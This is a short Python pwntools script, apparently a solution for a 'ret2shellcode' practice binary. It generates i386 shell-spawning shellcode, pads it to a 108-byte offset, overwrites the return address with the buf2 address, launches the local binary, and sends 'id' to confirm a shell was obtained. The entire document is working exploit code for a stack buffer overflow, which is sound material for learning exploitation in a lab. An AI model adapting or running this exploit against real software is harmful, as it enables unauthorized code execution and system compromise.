#!/usr/bin/env python3
# ret2shellcode
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2shellcode"
OFFSET = 108

elf = ELF(BIN)
buf2 = elf.symbols["buf2"]
shellcode = asm(shellcraft.sh())
log.success("buf2 = %#x, shellcode = %d bytes" % (buf2, len(shellcode)))

payload = shellcode.ljust(OFFSET, b"\x90") + p32(buf2)
log.info("payload = %d bytes" % len(payload))

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)

p.sendline(b"id; echo RET2SHELLCODE_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
